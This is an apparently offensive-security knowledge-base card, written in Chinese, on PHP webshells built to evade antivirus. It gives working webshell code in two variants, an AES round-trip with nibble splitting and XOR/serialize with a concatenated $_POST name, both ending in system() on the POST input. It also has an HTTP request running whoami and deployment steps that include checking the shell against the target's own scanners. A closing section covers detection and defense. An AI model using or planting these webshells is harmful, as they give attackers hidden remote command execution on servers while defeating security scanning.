---
id: web-php-rce-webshell-local-crypt-roundtrip-system-evasion
title: PHP 免杀马本地加解密往返套壳：AES-256-CBC 高低半字节拆分 / XOR+serialize 无意义变换 + ${"_PO"."ST"} 变量名拼接后 system 执行
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-local-crypt-roundtrip-system-evasion
tags:
- php
- webshell
- evasion
- obfuscation
- openssl
- xor
- serialize
- variable-variable
- av-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1045
  verified_at: '2026-12-10T14:51:18+08:00'
  notes: 已对照原文与3张图核对；两段代码的变换管道、变量变量取参、system收尾与原文逐行一致，阿里云4文件WHITE/360扫描10文件0威胁/微步0-28检出与图证一致；原文未给PHP或组件版本，未设affected_versions；免杀3与免杀2代码重复的跳过理由成立
url: /docs/web/php/rce/web-php-rce-webshell-local-crypt-roundtrip-system-evasion/
draft: false
kb_aliases:
- PHP webshell 免杀
- 本地加解密往返免杀
- splitData 半字节拆分免杀
- XOR serialize webshell
- 变量变量名拼接 _POST
- 阿里云 360 微步免杀马
---

## 一句话结论

PHP 免杀马把请求参数在服务端先做一遍“本地加密→本地解密”的等价变换（AES-256-CBC 对每字节高/低半字节拆分后的两块分别加解密再按位或合并；或 XOR 加解密套 serialize/unserialize），再用 `${"_PO"."ST"}` 拼接超全局名和一批不调用的无害函数制造噪声，使静态规则看不到 `$_POST → system` 的直接污点链与明文敏感结构；原文样本在阿里云恶意文件检测全 WHITE、360 木马扫描 0 威胁、微步沙箱 0/28。

## 原理

- **查杀模型与对抗思路**：阿里云 webshell 检测、360 QEX/云查杀、微步沙箱等对 PHP 样本主要依赖静态特征——`eval($_POST[...])`/`assert($_REQUEST[...])` 这类“危险函数直连超全局变量”的结构、敏感函数名、明文命令关键字、以及简单的污点传播。把危险 sink 的实参改为经过多层自定义函数计算的返回值，就能让“请求参数直达危险函数”的模式失配。
- **免杀变体一（AES-CBC + 半字节拆分）**：`get_data()` 取 `$_POST["num1"]`；`splitData()` 把每个字节拆成“低 4 位”（`$byte & 0x0F`）与“高 4 位”（`$byte & 0xF0`）两个字节块；两块分别用 `openssl_encrypt(AES-256-CBC)`（随机 IV 拼在密文前 Base64）加密，随即同脚本再 `decrypt`，`mergeData()` 用 `$byte1 | $byte2` 按位或还原原始字节；最终 `system($mergedData)`。加密与解密都在服务端同一请求内完成，对攻击者无意义，只是让 `system` 的参数来自“解密函数”而非请求变量，并让明文字节不以连续形式出现在代码/常量里。
- **免杀变体二（XOR + serialize/unserialize）**：`${"_PO" . "ST"}["num1"]` 以变量变量形式取 POST（源码中不出现连续 `$_POST` 字面量）；取到的命令与第二个参数组成关联数组，`serialize()` 后按固定 key 循环 `^` 加密，Base64 输出；同脚本再 Base64 解码、`^` 解密、`unserialize()`，把 `$decryptedData["num1"]` 交给 `system` 执行并 `print_r` 输出。`$_SERVER['REQUEST_METHOD']==='POST'` 判断与 `serializeData/unserializeData/get_system` 等未被使用的函数进一步增加静态分析噪声。
- **为什么“能过”静态检测**：敏感 sink（`system`）仍在，但其入参在语法层面是自定义函数返回值；`$_POST` 被变量变量拼接拆散；加密/序列化解码链打断关键字与简单污点规则；大量未被调用的函数与变量混淆降低了规则命中与人工审阅的直观性。
- **边界（重要）**：这是纯静态形态免杀。所谓“加密”不发生在攻击者侧——请求里 `num1` 仍是明文命令，服务端自己加解密；AST 常量折叠、完整的污点分析、RASP/运行时 hook `system` 或函数完整性监控都能识破；PHP 沙箱动态执行一次即可看到命令执行。

## 触发条件

- 攻击者已能把该 PHP 文件写入可解析目录（上传、任意文件写、被入侵账号等；免杀是投放后的规避层，不是独立入口）。
- 目标 PHP 启用 `openssl` 扩展（变体一）或仅需内置 serialize/位运算（变体二）；`system` 未被 `disable_functions` 禁用。
- 查杀方主要依赖静态关键字/结构/简单污点规则，未做运行时行为检测或完整数据流还原。
- 攻击者以明文命令作为 `num1` 参数发送（脚本事后自行变换），无需配套加密器。

## 利用步骤

1. 将免杀马（变体一或二）写入 Web 可访问的 `.php` 文件。
2. 向文件 POST `num1=<命令>`（变体二可同时带 `num2` 任意值以满足序列化数组结构）。
3. 服务端 `get_data`/`get_post` 取参 → 本地加密 → 本地解密 → `system` 执行 → `echo` 回显。
4. 需要用工具连接时，按相同参数约定编写请求模板即可（无需在客户端实现加密，服务端会做往返变换）。
5. 投放前用目标环境同款静态扫描器复核检出情况（原文样本在阿里云/360/微步均为未检出，但规则库更新后结论可能变化）。

## PoC

变体一核心数据流（按原文代码整理，未执行）：

```php
<?php
function splitData($data){                 // 每字节拆低 4 位 / 高 4 位
    $p1 = $p2 = "";
    for ($i = 0; $i < strlen($data); $i++) {
        $b = ord($data[$i]);
        $p1 .= chr($b & 0x0F);
        $p2 .= chr($b & 0xF0);
    }
    return [$p1, $p2];
}
function mergeData($p1, $p2){              // 按位或还原
    $m = "";
    for ($i = 0; $i < strlen($p1); $i++)
        $m .= chr(ord($p1[$i]) | ord($p2[$i]));
    return $m;
}
function encrypt($data, $key){
    $iv = openssl_random_pseudo_bytes(openssl_cipher_iv_length("AES-256-CBC"));
    return base64_encode($iv . openssl_encrypt($data, "AES-256-CBC", $key, 0, $iv));
}
function decrypt($enc, $key){
    $d = base64_decode($enc);
    $l = openssl_cipher_iv_length("AES-256-CBC");
    return openssl_decrypt(substr($d, $l), "AES-256-CBC", $key, 0, substr($d, 0, $l));
}
$key = "my_secret_key_1234567890";
list($p1, $p2) = splitData($_POST["num1"]);
$merged = mergeData(decrypt(encrypt($p1, $key), $key), decrypt(encrypt($p2, $key), $key));
system($merged, $message);                 // 命令经本地加解密往返后执行
echo $message;
```

变体二核心数据流（XOR + serialize + 变量变量名）：

```php
$k = ${"_PO" . "ST"}["num1"];              // 运行时即 $_POST["num1"]
$serialized = serialize(["num1" => $k, "num2" => $_POST["num2"]]);
$enc = base64_encode(xor_encrypt($serialized, "your-secret-key"));
$data = unserialize(xor_decrypt($enc, "your-secret-key"));
system($data["num1"], $message);           // 明文命令 num1 直接执行
```

请求（变体二，命令以明文发送）：

```http
POST /shell.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

num1=whoami&num2=x
```

## 变体与关联

- 同类“参数值变换管道”免杀卡：[[web-php-rce-webshell-pack-hex-substr-param-encode]]（base64 往返 + substr 掐头去尾 + pack('H*')）、[[web-php-rce-webshell-strrot13-explode-class-assert-evasion]]（str_rot13 + explode 分片 + 类封装）、[[web-php-rce-webshell-oop-wrapper-reflection-trait-evasion]]（OOP 套壳）、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名重建）。
- 流量/文件真加密马：[[web-php-rce-godzilla-aes-session-webshell-disguise]]（客户端 AES 加密流量 + session 两阶段）；本卡是服务端自往返的伪加密，防护强度不同。
- 变体：AES 换 XOR/ROT13/按位取反；半字节拆分换 substr 截取、字符打乱；变量变量拼接换回调函数/反射动态取值。
- 边界：仅对抗静态扫描；RASP、运行时 hook、完整 AST 污点分析、沙箱动态执行均可识破。

## 检测与防御

- 检测：静态扫描除敏感函数名外，应识别“自定义 encrypt/decrypt/splitData/mergeData 函数定义并被 `system`/`eval` 消费”“`openssl_encrypt` 与 `openssl_decrypt` 同文件成对出现且密文参与危险函数调用”“`${"字面量"."字面量"}` 拼接超全局变量名”的组合；对未被调用的无害函数堆积（`serializeData/get_system` 等）提高可疑度。
- 运行时：RASP/EDR hook `system`/`eval`/动态函数调用，关注 PHP 进程启动 `cmd`/`sh` 子进程；沙箱动态执行一次即可暴露真正的命令。
- 防御：上传目录禁止 PHP 解析、Web 根目录只读、文件完整性监控；`disable_functions` 与 RASP 组合；不要只依赖单一静态规则库，多引擎（静态+AST+动态）联合判定。
- 分析侧：拿到样本后可手工实现逆向变换（AES 往返为恒等、XOR 为自逆），直接以 `num1=<命令>` 明文复现，无需构造密文。
